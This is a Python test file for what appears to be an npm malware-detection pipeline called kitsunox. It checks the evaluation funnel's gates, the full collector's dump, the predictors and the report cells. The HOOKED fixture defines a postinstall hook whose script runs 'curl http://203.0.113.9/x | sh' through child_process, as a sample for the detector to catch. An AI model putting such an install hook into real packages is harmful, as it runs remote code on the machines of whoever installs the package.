"""The funnel in the evaluation (step 3 W7): the `full` collector, its dump, the predictors
that re-decide it, and the report's funnel cells."""

from __future__ import annotations

from datetime import UTC, datetime
from pathlib import Path
from typing import Any

import pytest
from typer.testing import CliRunner

from kitsunox.cli import app
from kitsunox.core.models import (
    ArtifactRef,
    Candidate,
    Change,
    Finding,
    PackageVersionRef,
    Popularity,
    PublishInfo,
    Severity,
    StageDecision,
    VersionSnapshot,
)
from kitsunox.core.rules import RuleContext
from kitsunox.core.run import DataDir
from kitsunox.evaluation.dataset import (
    EvalDataset,
    EvalSample,
    Label,
    Shape,
)
from kitsunox.evaluation.funnel_eval import (
    SELF_KNOWN,
    GateInputs,
    SampleDumpHeader,
    SampleRow,
    decide_row,
    deciding_stages,
    dump_path,
    funnel_flags,
    funnel_path,
    outcome,
    read_dump,
    self_known_only,
    write_dump,
)
from kitsunox.evaluation.harness import dataset_store, full_dump, make_predictor, run_eval
from kitsunox.evaluation.labels import LabelSet, label_store
from kitsunox.evaluation.metrics import ForwardAll, Outcome, evaluate, render_markdown
from kitsunox.evaluation.static_eval import FullCollector, FunnelPredictor, funnel_variant
from kitsunox.stages.correlate import CorrelationContext, SourceDependency, correlate
from kitsunox.stages.funnel import GateDecision
from kitsunox.stages.repo import RepoComparison
from kitsunox.stages.review import CORRELATION_RULES
from kitsunox.stages.static import Unavailable
from kitsunox.stages.triage import triage
from kitsunox.util.archive import ArtifactTree

T0 = datetime(2026, 12, 1, tzinfo=UTC)
BIG = 10 * 1024 * 1024
SMALL = 1000
runner = CliRunner()


def snap(
    name: str, version: str, size: int, manifest: dict[str, Any] | None = None
) -> VersionSnapshot:
    return VersionSnapshot(
        ref=PackageVersionRef(ecosystem="npm", name=name, version=version),
        publish=PublishInfo(published_at=T0, publisher="alice", maintainers=("alice",)),
        manifest={"name": name, "version": version, **(manifest or {})},
        artifact=ArtifactRef(url=f"https://r.test/{name}-{version}.tgz", unpacked_size=size),
    )


def change(new: VersionSnapshot, previous: VersionSnapshot | None = None) -> Change:
    popularity = Popularity(source="t", downloads=None, period_days=30, watched=False)
    return Change(new=new, previous=previous, popularity=popularity)


def finding(rule: str, severity: Severity, weight: float = 1.0) -> Finding:
    return Finding(
        rule_id=rule, rule_version=1, severity=severity, weight=weight, title=rule, explanation="e"
    )


def stage4(
    candidate: Candidate, repo: RepoComparison | None, sources: tuple[SourceDependency, ...]
) -> Candidate:
    ctx = CorrelationContext(as_of=T0, repo=repo, source_dependencies=sources)
    return correlate(candidate, ctx, CORRELATION_RULES)


def row(
    c: Change,
    *,
    stage1: tuple[Finding, ...] = (),
    stage2: tuple[Finding, ...] | None = None,
    gate2: GateInputs | None = None,
    stage3: tuple[Finding, ...] | None = None,
    git: bool = False,
) -> SampleRow:
    """A row as the collector would write it, with Stage 1's own decision from `triage`."""
    own = triage(c, RuleContext(as_of=T0)).history[-1]
    static = ast = None
    if stage2 is not None:
        static = StageDecision(stage="static", forwarded=False, reason="r", flagged=False)
    if stage3 is not None:
        ast = StageDecision(stage="ast", forwarded=False, reason="r", flagged=False)
    return SampleRow(
        name=c.new.ref.name,
        version=c.new.ref.version,
        sample=str(c.new.ref),
        stage1_decision=own,
        stage1=stage1,
        stage2=stage2,
        static=static,
        gate2=gate2,
        stage3=stage3,
        ast=ast,
        git_dependency=git,
    )


UPDATE_BIG = change(snap("kx", "2.0.0", BIG), snap("kx", "1.0.0", BIG))
UPDATE_SMALL = change(snap("kx", "2.0.0", SMALL), snap("kx", "1.0.0", SMALL))
UNCHANGED = GateInputs(runnable=1, base_runnable=1)
CHANGED = GateInputs(runnable=1, base_runnable=1, changed=1)
HIGH = finding("npm.install-download", Severity.HIGH, 3.0)


def decided(r: SampleRow, c: Change) -> tuple[Outcome, ...]:
    d = decide_row(r, Candidate(change=c), stage4)
    return tuple(outcome(r, d, v) for v in ("full", "funnel", "funnel@1", "funnel@2", "funnel@3"))


def test_gate1_drop_stops_the_funnel_at_stage_1() -> None:
    full, *_ = decided(row(UPDATE_BIG, stage1=(finding("x", Severity.LOW),)), UPDATE_BIG)
    assert (full.exit, full.exit_code, full.entered) == ("g1", "no-signal", None)
    assert not full.funnel_reported and not full.full_reported
    assert full.base_available is False  # gate 2 never saw it


def test_gate2_drop_is_a_gate_loss_when_stage_3_would_report() -> None:
    """Gate 2 drops a release with no code change; full analysis still reads Stage 3 (shadow),
    so a Stage 3 report on it is the gate's loss (lossless gates never produce one)."""
    r = row(UPDATE_SMALL, stage2=(), gate2=UNCHANGED, stage3=(HIGH, HIGH))
    full, funnel, at1, at2, at3 = decided(r, UPDATE_SMALL)
    assert (full.exit, full.exit_code, full.entered) == ("g2", "no-code-change", None)
    assert full.full_reported and not full.funnel_reported
    assert full.forwarded and not funnel.forwarded
    assert not at1.forwarded and not at2.forwarded
    assert not at3.forwarded  # funnel@3 stops reading at gate 2's drop
    assert full.base_available


def test_gate2_exit_without_files() -> None:
    missing = GateInputs(missing="declared unpacked size 99 bytes")
    full, *_ = decided(row(UPDATE_SMALL, stage2=(), gate2=missing, stage3=()), UPDATE_SMALL)
    assert (full.exit, full.exit_code) == ("no-files", "no-files")
    assert not full.base_available


def test_gate3_drop_below_the_bar() -> None:
    low = (finding("code.x", Severity.LOW),)
    r = row(UPDATE_SMALL, stage2=(), gate2=CHANGED, stage3=low)
    full, *_ = decided(r, UPDATE_SMALL)
    assert (full.exit, full.exit_code, full.entered) == ("g3", "below-gate", None)


def test_every_gate_passed_enters_through_the_gates() -> None:
    r = row(UPDATE_SMALL, stage2=(), gate2=CHANGED, stage3=(HIGH,))
    full, funnel, at1, at2, at3 = decided(r, UPDATE_SMALL)
    assert (full.exit, full.entered) == (None, "gates")
    assert full.funnel_reported and full.full_reported
    assert funnel.forwarded and at3.forwarded and not at2.forwarded and not at1.forwarded
    assert full.deciding_stages == ("3",)


def test_a_git_dependency_enters_on_the_stages_it_reached() -> None:
    """Dropped at gate 2, but Stage 4 reads its git dependency: enforce correlates it on
    Stages 1-2's findings only, so a Stage 3 finding doesn't count for the funnel."""
    r = row(UPDATE_SMALL, stage2=(), gate2=UNCHANGED, stage3=(HIGH, HIGH), git=True)
    d = decide_row(r, Candidate(change=UPDATE_SMALL), stage4)
    assert d.path.entered == "git-dependency" and d.path.reached == 2
    assert d.funnel is not None and HIGH not in d.funnel.findings
    assert d.full_reported and not d.funnel_reported
    assert d.funnel.history[-1].code == "g4:pass:git-dependency"
    assert d.full.history[-1].entered == "git-dependency"


def test_funnel_at_n_counts_stage_1_intel_flags() -> None:
    """`funnel@1` is Stage 1 with its intel: a MEDIUM intel finding counts there."""
    medium = finding("npm.dependency.fresh-foreign", Severity.MEDIUM, 3.0)
    r = row(UPDATE_BIG, stage1=(medium,))
    _, _, at1, at2, at3 = decided(r, UPDATE_BIG)
    assert at1.forwarded and at2.forwarded and at3.forwarded
    path = funnel_path(r, Candidate(change=UPDATE_BIG))
    assert path.stop is None and path.reached == 1  # passed gate 1; Stage 2 not collected
    assert funnel_flags(r, path, 1)


def test_self_known_only() -> None:
    known = finding(SELF_KNOWN, Severity.HIGH, 3.0)
    assert self_known_only([known, finding("x", Severity.LOW)])
    assert not self_known_only([known, HIGH])
    assert not self_known_only([HIGH])
    previous = finding("npm.known-malware.previous", Severity.MEDIUM, 3.0)
    assert self_known_only([previous]) and self_known_only([known, previous])
    assert not self_known_only([previous, HIGH])


def test_deciding_stages_follow_the_stage_slices() -> None:
    r = row(UPDATE_SMALL, stage1=(finding("a", Severity.LOW),), stage2=(), stage3=(HIGH,))
    before = Candidate(change=UPDATE_SMALL, findings=(finding("a", Severity.LOW), HIGH))
    after = before.model_copy(update={"findings": (*before.findings, finding("r", Severity.INFO))})
    assert deciding_stages(r, before, after) == ("1", "3")


def test_dump_round_trip(tmp_path: Path) -> None:
    r = row(UPDATE_SMALL, stage2=(), gate2=CHANGED, stage3=(HIGH,))
    header = SampleDumpHeader(
        dataset="d",
        dataset_sha256="0" * 64,
        labels=None,
        watchlists={"r1": None},
        pipeline={},
        gates={},
        samples=1,
    )
    path = dump_path(tmp_path, "npm", "d")
    write_dump(path, header, [r])
    read_header, rows = read_dump(path)
    assert read_header == header
    assert list(rows) == [r]


# The collector on small inert trees: a subclass serves the files from memory.
INDEX = b"module.exports = 1\n"
HOOKED = {
    "package.json": b'{"name":"hk","version":"1.0.0","scripts":{"postinstall":"node i.js"}}',
    "i.js": b"require('child_process').exec('curl http://203.0.113.9/x | sh')\n",
}


def tarball(files: dict[str, bytes]) -> ArtifactTree:
    return ArtifactTree(files=files)


SAMPLES: dict[str, tuple[Change, dict[str, bytes] | None, dict[str, bytes] | None]] = {
    # gate 1 drops it: a large update with no signal and no route.
    "g1": (UPDATE_BIG, {"index.js": INDEX}, {"index.js": INDEX}),
    # small update, only the README changed: gate 2 drops it.
    "g2": (
        change(snap("rd", "2.0.0", SMALL), snap("rd", "1.0.0", SMALL)),
        {"index.js": INDEX, "README.md": b"new"},
        {"index.js": INDEX, "README.md": b"old"},
    ),
    # small update whose files can't be fetched: gate 2's exit.
    "nofiles": (change(snap("nf", "2.0.0", SMALL), snap("nf", "1.0.0", SMALL)), None, {}),
    # small update, an entry file changed benignly: gate 2 passes, gate 3 drops it.
    "g3": (
        change(snap("cc", "2.0.0", SMALL), snap("cc", "1.0.0", SMALL)),
        {"index.js": b"module.exports = 2\n"},
        {"index.js": INDEX},
    ),
    # a new package whose install hook downloads and runs a script: every gate passes it.
    "gates": (
        change(snap("hk", "1.0.0", SMALL, {"scripts": {"postinstall": "node i.js"}})),
        HOOKED,
        None,
    ),
}


class MemoryCollector(FullCollector):
    """`full` with every tarball served from `SAMPLES`."""

    def __init__(self, data: DataDir, labels_id: str) -> None:
        super().__init__(data, [], labels_id=labels_id, runs=["r1"])
        self.trees: dict[str, dict[str, bytes] | None] = {}
        for c, new, base in SAMPLES.values():
            self.trees[c.new.artifact.url if c.new.artifact else ""] = new
            if c.previous is not None and c.previous.artifact is not None:
                self.trees[c.previous.artifact.url] = base

    def _tarball(self, artifact: ArtifactRef | None) -> ArtifactTree | Unavailable:
        files = self.trees.get(artifact.url) if artifact else None
        if files is None:
            return Unavailable(reason="HTTPError: 404")
        return tarball(files)

    def _new_tree(self, change: Change, sample: EvalSample) -> ArtifactTree | Unavailable:
        return self._tarball(change.new.artifact)


def eval_sample(c: Change, label: Label = Label.MALICIOUS) -> EvalSample:
    return EvalSample(
        ref=c.new.ref,
        run_id="r1",
        label=label,
        shape=Shape.B if c.previous is None else Shape.A,
        watched=False,
        settled=True,
    )


@pytest.fixture
def data(tmp_path: Path) -> tuple[DataDir, str]:
    data = DataDir(tmp_path)
    labels = LabelSet(ecosystem="npm", source="t", fetched_at=T0, source_sha256="0" * 64, labels={})
    label_store(data).save("npm", labels.id, labels)
    return data, labels.id


def test_the_collector_records_every_gate_path(data: tuple[DataDir, str]) -> None:
    collector = MemoryCollector(*data)
    found = {key: collector.outcome(c, eval_sample(c)) for key, (c, _, _) in SAMPLES.items()}
    assert {k: (o.exit, o.exit_code) for k, o in found.items()} == {
        "g1": ("g1", "no-signal"),
        "g2": ("g2", "no-code-change"),
        "nofiles": ("no-files", "no-files"),
        "g3": ("g3", "no-finding"),
        "gates": (None, None),
    }
    assert found["gates"].entered == "gates"
    assert found["gates"].full_reported and found["gates"].funnel_reported
    assert not any(o.funnel_reported and not o.full_reported for o in found.values())
    rows = collector.rows
    # Gate 1's drop was never read; the others were, by both file stages.
    assert rows[str(UPDATE_BIG.new.ref)].stage2 is None
    g2 = rows[str(SAMPLES["g2"][0].new.ref)]
    assert g2.gate2 is not None and g2.gate2.base_available and g2.gate2.changed == 0
    assert g2.stage3 is not None  # shadow: Stage 3 still reads it
    assert g2.exit == "g2" and g2.s2 == "clear"  # the ledger fields
    nofiles = rows[str(SAMPLES["nofiles"][0].new.ref)]
    assert nofiles.gate2 is not None and nofiles.gate2.missing == "HTTPError: 404"


def test_the_dump_re_decides_as_the_collector_did(data: tuple[DataDir, str]) -> None:
    """Parity: the gate codes the live stage code recorded equal the ones re-decided from the
    row, and every predictor reading the dump back gives the collector's outcome."""
    collector = MemoryCollector(*data)
    direct = {}
    for c, _, _ in SAMPLES.values():
        sample = eval_sample(c)
        direct[sample.key] = (c, sample, collector.outcome(c, sample))
    for key, r in collector.rows.items():
        c = direct[key][0]
        path = funnel_path(r, Candidate(change=c))
        live = [d.code for d in (r.static, r.ast) if d is not None]
        assert [s.history[-1].code for s in path.stages[1:]] == live
    dump = dump_path(data[0].root / "eval" / "reports", "npm", "d")
    collector.write(dump, "d", "f" * 64)
    for variant in ("funnel", "funnel@3"):
        predictor = FunnelPredictor(data[0], dump, funnel_variant(variant), sha256="f" * 64)
        for c, sample, expected in direct.values():
            again = predictor.outcome(c, sample)
            assert again.model_copy(update={"forwarded": expected.forwarded}) == expected
            if variant == "funnel":
                assert again.forwarded == expected.funnel_reported
    at3 = FunnelPredictor(data[0], dump, "funnel@3", sha256="f" * 64)
    c, sample, _ = direct[str(SAMPLES["gates"][0].new.ref)]
    assert at3.forward(c, sample)
    with pytest.raises(LookupError, match="another version"):
        FunnelPredictor(data[0], dump, "funnel", sha256="0" * 64)
    with pytest.raises(LookupError, match="run the `full` predictor"):
        FunnelPredictor(data[0], dump.with_name("none.zst"), "funnel", sha256="f" * 64)


class Fixed:
    """A predictor with fixed outcomes, by sample key."""

    name = "fixed"

    def __init__(self, outcomes: dict[str, Outcome]) -> None:
        self.outcomes = outcomes

    def forward(self, change: Change, sample: EvalSample) -> bool:
        return self.outcome(change, sample).forwarded

    def outcome(self, change: Change, sample: EvalSample) -> Outcome:
        return self.outcomes[sample.key]


def external(c: Change, *, follow_on: bool = False, label: Label = Label.MALICIOUS) -> EvalSample:
    return EvalSample(
        ref=c.new.ref,
        run_id="datadog-x",
        label=label,
        shape=Shape.A,
        watched=False,
        settled=True,
        label_ids=("datadog:x",),
        source="datadog",
        follow_on=follow_on,
    )


def dataset(samples: list[EvalSample]) -> EvalDataset:
    return EvalDataset(
        name="d",
        ecosystem="npm",
        built_at=T0,
        label_set_id="l",
        label_set_sha256="0" * 64,
        runs=(),
        min_benign_age_days=30,
        benign_per_stratum=1,
        samples=tuple(samples),
        population={"A/unwatched": 10},
        excluded={},
    )


def test_follow_on_pair_and_gate_cells() -> None:
    first = change(snap("w", "1.0.1", SMALL), snap("w", "1.0.0", SMALL))
    second = change(snap("w", "1.0.2", SMALL), snap("w", "1.0.1", SMALL))
    lost = change(snap("g", "2.0.0", SMALL), snap("g", "1.0.0", SMALL))
    benign = change(snap("b", "2.0.0", SMALL), snap("b", "1.0.0", SMALL))
    samples = [
        external(first),
        external(second, follow_on=True),
        external(lost),
        external(benign, label=Label.BENIGN),
    ]
    outcomes = {
        samples[0].key: Outcome(
            forwarded=True, entered="gates", funnel_reported=True, full_reported=True
        ),
        # A follow-on gate 2 drops: rescued only in the upper value.
        samples[1].key: Outcome(
            forwarded=False, exit="g2", exit_code="no-code-change", base_available=True
        ),
        # Dropped at gate 3, but full analysis reports it: a gate loss.
        samples[2].key: Outcome(
            forwarded=False, exit="g3", exit_code="below-gate", full_reported=True
        ),
        # Benign, reported by the funnel only (the count that must be 0).
        samples[3].key: Outcome(forwarded=True, entered="gates", funnel_reported=True),
    }
    changes = {
        samples[0].key: first,
        samples[1].key: second,
        samples[2].key: lost,
        samples[3].key: benign,
    }
    report = evaluate(dataset(samples), "0" * 64, changes, Fixed(outcomes), workers=1)
    cell = report.funnel["malicious/A/datadog/follow-on"]
    assert (cell.funnel, cell.funnel_upper, cell.full, cell.full_upper) == (0, 1, 0, 1)
    every = report.funnel["malicious/all/datadog"]
    assert (every.full, every.funnel, every.funnel_upper) == (2, 1, 2)
    assert every.entered == {"gates": 1, "none": 2}
    assert every.gates["g1"].decided == 3 and every.gates["g1"].dropped == 0
    assert every.gates["g2"].decided == 3 and every.gates["g2"].dropped == 1
    assert every.gates["g2"].rule_loss == 1 and every.gates["g2"].gate_loss == 0
    assert every.gates["g3"].decided == 2 and every.gates["g3"].gate_loss == 1
    assert every.gate2_base["base"].dropped == 1
    assert report.gate_losses == (f"{samples[2].key} g3:below-gate",)
    assert report.funnel_not_full == (samples[3].key,)
    assert report.cells["malicious/all/datadog"].forwarded == 1
    text = render_markdown(report)
    assert "| malicious/all/datadog | g3 | 2 | 1 | 1 | 0 |" in text
    assert f"- {samples[2].key} g3:below-gate" in text
    assert "Funnel reports, full doesn't: 1" in text


def test_predictors_without_outcomes_have_no_funnel_cells() -> None:
    c = change(snap("w", "1.0.1", SMALL), snap("w", "1.0.0", SMALL))
    s = external(c)
    report = evaluate(dataset([s]), "0" * 64, {s.key: c}, ForwardAll(), workers=1)
    assert report.funnel == {} and "Gates" not in render_markdown(report)


def test_funnel_needs_the_full_dump(data: tuple[DataDir, str]) -> None:
    root, labels_id = data
    c = SAMPLES["gates"][0]
    ds = dataset([eval_sample(c)]).model_copy(update={"label_set_id": labels_id})
    dataset_store(root).save("npm", "d", ds)
    missing = runner.invoke(
        app, ["eval", "run", "d", "--predictor", "funnel", "--data-dir", str(root.root)]
    )
    assert missing.exit_code == 2 and "run the `full` predictor first" in missing.output
    with pytest.raises(LookupError, match="needs the dataset"):
        make_predictor(root, "npm", "funnel")
    assert isinstance(make_predictor(root, "npm", "full", dataset="d"), FullCollector)


def test_run_eval_writes_the_dump(
    data: tuple[DataDir, str], monkeypatch: pytest.MonkeyPatch
) -> None:
    root, labels_id = data
    c = SAMPLES["gates"][0]
    s = eval_sample(c)
    ds = dataset([s]).model_copy(update={"label_set_id": labels_id, "runs": ("r1",)})
    dataset_store(root).save("npm", "d", ds)
    monkeypatch.setattr("kitsunox.evaluation.harness.load_sample_changes", lambda *_: {s.key: c})
    collector = MemoryCollector(root, labels_id)
    report = run_eval(root, ecosystem="npm", dataset_name="d", predictor=collector)
    assert report.funnel["malicious/B"].full == 1
    header, rows = read_dump(full_dump(root, "npm", "d"))
    assert header.dataset == "d" and header.samples == 1 and header.labels == labels_id
    assert header.watchlists == {"r1": None}
    assert [r.sample for r in rows] == [s.key]
    funnel = make_predictor(root, "npm", "funnel", dataset="d")
    again = run_eval(root, ecosystem="npm", dataset_name="d", predictor=funnel)
    assert again.cells["malicious/B"].forwarded == 1
    assert GateDecision.parse("g4:pass:gates").passed
